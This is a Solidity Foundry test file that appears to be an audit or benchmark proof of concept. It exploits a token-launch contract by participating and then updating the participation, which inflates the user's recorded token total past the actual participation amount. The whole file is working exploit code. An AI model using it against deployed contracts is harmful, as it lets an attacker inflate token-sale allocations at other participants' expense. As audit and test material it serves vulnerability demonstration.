// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L03_r4 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _setPriceTwo();

        // Fund attacker from user1's existing balance (2000 tokens).
        vm.prank(user1);
        currency.transfer(attacker, 2000 * 10 ** launch.tokenDecimals());

        _attacker(attacker);
        _measureToken(address(currency));

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");
        bytes32 userId = keccak256("attacker-user");

        _participate(attacker, p1, userId, 500 * 10 ** launch.tokenDecimals());
        _update(attacker, p1, p2, userId, 1000 * 10 ** launch.tokenDecimals());

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId);
        ParticipationInfo memory info = launch.getParticipationInfo(p2);
        assertGt(recorded, info.tokenAmount, "userTokens not inflated");
    }

    function _setPriceTwo() private {
        CurrencyConfig memory cfg =
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        vm.prank(manager);
        launch.setLaunchGroupCurrency(testLaunchGroupId, address(currency), cfg);
    }

    function _participate(address user, bytes32 pid, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(
            address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, bytes32 prevPid, bytes32 newPid, bytes32 userId, uint256 tokenAmount)
        private
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevPid,
            newLaunchParticipationId: newPid,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(
            address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount)
        );
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
